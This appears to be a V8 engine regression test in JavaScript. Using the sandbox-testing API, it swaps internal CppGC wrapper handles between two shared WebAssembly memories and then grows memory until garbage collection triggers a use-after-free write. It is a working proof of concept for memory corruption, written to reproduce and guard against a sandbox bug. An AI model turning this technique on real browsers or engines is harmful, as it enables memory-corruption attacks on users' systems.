// Copyright 2026 the V8 project authors. All rights reserved.
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

// Flags: --sandbox-testing

let mem1 = new WebAssembly.Memory(
    {initial: 2, maximum: 20077, shared: true, address: 'i32'});
let mem2 = new WebAssembly.Memory(
    {initial: 2, maximum: 20077, shared: true, address: 'i32'});

let managed1 = Sandbox.readObjectField(mem1, 'managed_backing_store');
let managed2 = Sandbox.readObjectField(mem2, 'managed_backing_store');

// Untag the pointers to the CppGCManagedBase objects
let addr1 = managed1 - 1;
let addr2 = managed2 - 1;

let view1 = new DataView(new Sandbox.MemoryView(addr1, 16));
let view2 = new DataView(new Sandbox.MemoryView(addr2, 16));

// Swap mem1's CppGC wrapper handle with mem2's so mem1 points to mem2's
// backing store after mem2 is collected.
const kCppGcWrapperOffset = Sandbox.getFieldOffset(
    Sandbox.getInstanceTypeIdFor('CPP_GCMANAGED_BASE_TYPE'), 'cpp_gc_wrapper');
let handle2 = view2.getUint32(kCppGcWrapperOffset, true);

view1.setUint32(kCppGcWrapperOffset, handle2, true);

// Drop mem2 so it becomes eligible for Garbage Collection
mem2 = null;
managed2 = null;
view2 = null;

let arrs = [];
// Grow memory to push V8 closer to the external memory limit.
// We simultaneously do Wasm memory growth and external ArrayBuffer
// allocation. Eventually, `mem1.grow()` will hit the exact threshold
// during its `UpdateEstimatedSize()` step and trigger a Garbage Collection.
// That GC sweeps the unreachable `mem2` and frees its ManagedPtrDestructor.
// When the GC returns, `UpdateEstimatedSize()` executes a UAF write on it!
for (let i = 0; i < 1000; i++) {
    mem1.grow(10);
    arrs.push(new ArrayBuffer(1024 * 1024));
}
